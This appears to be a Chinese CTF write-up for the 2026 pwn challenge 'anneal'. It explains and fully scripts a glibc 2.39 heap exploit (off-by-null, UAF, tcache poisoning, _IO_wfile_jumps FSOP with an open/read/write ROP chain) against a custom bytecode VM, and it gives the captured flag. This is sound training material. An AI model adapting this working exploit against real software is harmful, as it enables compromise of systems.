---
title: 神舟2026 anneal Writeup
description: 分析神舟 2026 PWN 题 anneal 的自定义字节码虚拟机协议，并在 glibc 2.39 下串联堆泄露、off-by-null、UAF 与 _IO_wfile_jumps FSOP 完成 ORW。
pubDate: '2026-10-31'
category: Write-ups
tags:
- CTF
- PWN
- Writeup
- 赣网杯
cover: terminal
---

2026 赣网杯线上预选赛 Pwn，300 分。附件是 PIE 二进制加自带 glibc 2.39。

## 思路

`pwn` 是一个自定义字节码虚拟机，opcode 覆盖 alloc / read / free / leak / seal / exit。输入要先过一层编码：4 字节长度、2 字节校验和，再和一段流密钥异或。把编码器逆出来，就等于拿到一个受控的 malloc/free/读写接口。

利用链按 glibc 2.39 走：

1. 分配并释放 0x110 的 tcache 块，再申请回来，`leak` 它的 fd，得到 `chunk >> 12`，这是一次堆地址泄露。
2. 申请 0x4f0，再申请 0x800 守卫块，释放 0x4f0 后重新申请，读出 unsorted bin 的 fd，减 `0x204b20` 得 libc 基址。
3. `seal` 在 0x4f0 的块上制造 off-by-null，把它和后面 0x500 的块向前合并进 top，同时留一个悬空指针。
4. 用这个 UAF 把 0x20 的 tcache 块毒化成 `_IO_list_all`，指针按 safe-linking 用 `堆>>12` 编码。
5. 在 `heap+0x8a0` 伪造 FILE，vtable 指 `_IO_wfile_jumps`，wide_data 走 `setcontext`，ROP 依次 open 五个候选 flag 路径、read、write、exit。

触发点在虚拟机执行 `exit` 时，走 libc 的 `_IO_flush_all_lockp`。

## 关键点

- 密钥流由线性同余序列按字节取位生成，`ks()` 必须和二进制逐位一致，差一位 VM 就不认 opcode。
- 校验和只覆盖 body，不含 6 字节头；长度字段含头。
- 本地要带附件里的 `ld-linux-x86-64.so.2` 和 `libc.so.6`，用 `--library-path ./attach` 指定，否则堆布局对不上。
- 首次远端重放挂在 `ModuleNotFoundError: No module named 'vm'`，因为脚本把 helper 拆成了单独模块，而重放只拷单文件。现在脚本自包含，只依赖 pwntools。

## exp

```python
#!/usr/bin/env python3
# anneal exploit -- SELF CONTAINED (do not import local helper modules;
# the replay harness copies only this single file).
import sys, struct, time, re
from pwn import *

context.log_level = 'error'

# ---------- fixed layout facts (glibc 2.39, this binary) ----------
HEAP_A_OFF      = 0x2a0
FFAKE_OFF       = 0x8a0
A2_USER_OFF     = 0x10a0
A2_CHUNK_OFF    = 0x1090

ARENA_LEAK_OFF  = 0x204b20

OFF_IO_WFILE_JUMPS = 0x203228
OFF_IO_LIST_ALL    = 0x2054c0
OFF_SETCONTEXT     = 0x4a960
OFF_OPEN           = 0x11b3f0
OFF_READ           = 0x11bd20
OFF_WRITE          = 0x11c830
OFF_EXIT           = 0x47ba0
G_POP_RDI    = 0x10c08d
G_POP_RSI    = 0x110b7d
G_POP_RSP    = 0x3c068
G_RET        = 0x28a92
G_MOV_EDX_80 = 0x9a5b0

PATHS = [b'flag', b'/flag', b'flag.txt', b'/flag.txt', b'./flag']

LOCAL_ARGV = ['./attach/ld-linux-x86-64.so.2', '--library-path', './attach', './attach/pwn']

# ---------------- inline VM bytecode encoder ----------------
M = 0xffffffff

def ks(n):
    edx = 0xc3a5e197
    out = bytearray()
    for i in range(n):
        r9 = edx
        edx = (edx * 0x1000193) & M
        out.append((r9 >> (8 * (i & 3))) & 0xff)
        edx = (edx + i - 0x7ee3623b) & M
    return bytes(out)

def checksum(body):
    eax = 0x6d3a9c1
    for c in body:
        eax ^= c
        eax = (eax * 0x1000193) & M
    return eax & 0xffff

def encode(prog):
    body = bytes(prog)
    n = 6 + len(body)
    plain = b'ANNL' + struct.pack('<H', checksum(body)) + body
    enc = bytes(a ^ b for a, b in zip(plain, ks(n)))
    return struct.pack('<I', n) + enc

def op_alloc(idx, size):
    return bytes([0xa3, idx]) + struct.pack('<H', size)
def op_read(idx):
    return bytes([0x17, idx])
def op_leak(idx, off):
    return bytes([0x91, idx]) + struct.pack('<H', off & 0xffff)
def op_seal(idx):
    return bytes([0x2e, idx])
def op_free(idx):
    return bytes([0x5c, idx])
def op_exit():
    return bytes([0xde])


def p64(x):
    return struct.pack('<Q', x)


def build_fake_file(F, libc):
    W = F + 0x250
    vt = F + 0x350
    chain = F + 0x400
    buf = F + 0x6a0
    fpstate = F + 0x740
    b = bytearray(0x7f8)

    def w(off, val):
        b[off:off+8] = p64(val)

    w(0x00, 0x8000)
    w(0x20, 0)
    w(0x28, 1)
    w(0x68, 0)
    w(0x88, 0)
    w(0xa0, W)
    w(0xa8, libc + G_POP_RSP)
    w(0xc0, 0)
    w(0xd8, libc + OFF_IO_WFILE_JUMPS)
    w(0xe0, fpstate)
    w(0x1c0, 0x1f80)
    w(0x250, chain)
    w(0x330, vt)
    w(0x350 + 0x68, libc + OFF_SETCONTEXT)

    slots = []
    def emit(x):
        slots.append(x)
    def call(fn):
        if len(slots) % 2 == 1:
            emit(libc + G_RET)
        emit(fn)

    poff = [0x600 + i * 0x20 for i in range(len(PATHS))]
    for p, po in zip(PATHS, poff):
        b[po:po+len(p)+1] = p + b'\x00'

    for po in poff:
        emit(libc + G_POP_RDI); emit(F + po)
        emit(libc + G_POP_RSI); emit(0)
        call(libc + OFF_OPEN)

    emit(libc + G_POP_RDI); emit(3)
    emit(libc + G_POP_RSI); emit(buf)
    emit(libc + G_MOV_EDX_80); emit(0); emit(0); emit(0)
    call(libc + OFF_READ)

    emit(libc + G_POP_RDI); emit(1)
    emit(libc + G_POP_RSI); emit(buf)
    emit(libc + G_MOV_EDX_80); emit(0); emit(0); emit(0)
    call(libc + OFF_WRITE)

    emit(libc + G_POP_RDI); emit(0)
    call(libc + OFF_EXIT)

    for i, v in enumerate(slots):
        off = 0x400 + i * 8
        assert off < 0x600, hex(off)
        b[off:off+8] = p64(v)
    return bytes(b)


def build_program():
    P = b''
    P += op_alloc(0, 0x108)
    P += op_free(0)
    P += op_alloc(0, 0x108)
    P += op_leak(0, 0)
    P += op_alloc(1, 0x4e8)
    P += op_alloc(2, 0x7f8)
    P += op_free(1)
    P += op_alloc(1, 0x4e8)
    P += op_leak(1, 0)
    P += op_alloc(3, 0x4e8)
    P += op_alloc(4, 0x4f8)
    P += op_read(3)
    P += op_seal(3)
    P += op_read(3)
    P += op_free(4)
    P += op_alloc(4, 0x18)
    P += op_alloc(5, 0x18)
    P += op_free(5)
    P += op_free(4)
    P += op_read(3)
    P += op_alloc(6, 0x18)
    P += op_alloc(7, 0x18)
    P += op_read(7)
    P += op_read(2)
    P += op_exit()
    return P


def recv_banner(p):
    try:
        b = p.recvuntil(b'anneal', timeout=6)
    except EOFError:
        log.warning('EOF before banner')
        return
    except Exception as e:
        log.warning('banner wait failed: %r', e)
        return
    if b'anneal' not in b:
        log.warning('no banner, got %r', b)
        return
    try:
        nxt = p.recv(1, timeout=0.5)
    except EOFError:
        return
    if nxt and nxt != b'\n':
        p.unrecv(nxt)


def read_hex_line(p):
    while True:
        ln = p.recvline(timeout=8)
        if ln is None or ln == b'':
            raise EOFError('timeout waiting for leak line')
        s = ln.strip()
        if s:
            return s


def connect(host, port):
    if host is None:
        return process(LOCAL_ARGV)
    last = None
    for _ in range(6):
        try:
            return remote(host, port)
        except Exception as e:
            last = e
            time.sleep(1)
    raise last


def exploit(host=None, port=None):
    p = connect(host, port)
    recv_banner(p)
    p.send(encode(build_program()))
    l1 = int(read_hex_line(p), 16)
    l2 = int(read_hex_line(p), 16)
    heap = l1 << 12
    libc = l2 - ARENA_LEAK_OFF
    log.info('heap=%#x libc=%#x A=%#x F=%#x', heap, libc, heap + HEAP_A_OFF, heap + FFAKE_OFF)

    F = heap + FFAKE_OFF
    a2u = heap + A2_USER_OFF
    a2c = heap + A2_CHUNK_OFF
    target = libc + OFF_IO_LIST_ALL

    buf1 = bytearray(0x4e8)
    buf1[0:4] = b'QENQ'
    buf1[0x4e0:0x4e8] = p64(0x4f0)

    buf2 = bytearray(0x4e8)
    buf2[0x00:0x08] = p64(a2c)
    buf2[0x08:0x10] = p64(a2c)
    buf2[0x4e0:0x4e8] = p64(0x4f0)

    buf3 = bytearray(0x4e8)
    buf3[0:8] = p64(target ^ (a2u >> 12))

    buf4 = bytearray(0x18)
    buf4[0:8] = p64(F)

    buf5 = build_fake_file(F, libc)

    p.send(bytes(buf1) + bytes(buf2) + bytes(buf3) + bytes(buf4) + buf5)
    out = p.recvall(timeout=10)
    return out


if __name__ == '__main__':
    if len(sys.argv) >= 3:
        out = exploit(sys.argv[1], int(sys.argv[2]))
    else:
        out = exploit()
    text = out.replace(b'\x00', b'\n').decode('latin-1')
    m = re.search(r'[A-Za-z0-9_]{2,}\{[^}\r\n]{1,120}\}', text)
    if m:
        print(m.group(0))
    else:
        sys.stdout.buffer.write(out)
        sys.stdout.flush()
```

## flag

```
flag{8qqLh3toLPgj0YCdK7dV40fCdAT2p39p}
```

## 相关

- [神舟2026-night_shift](../ctf-pwn-shen-zhou2026-night-shift/)
- PWN工具速查
- 堆
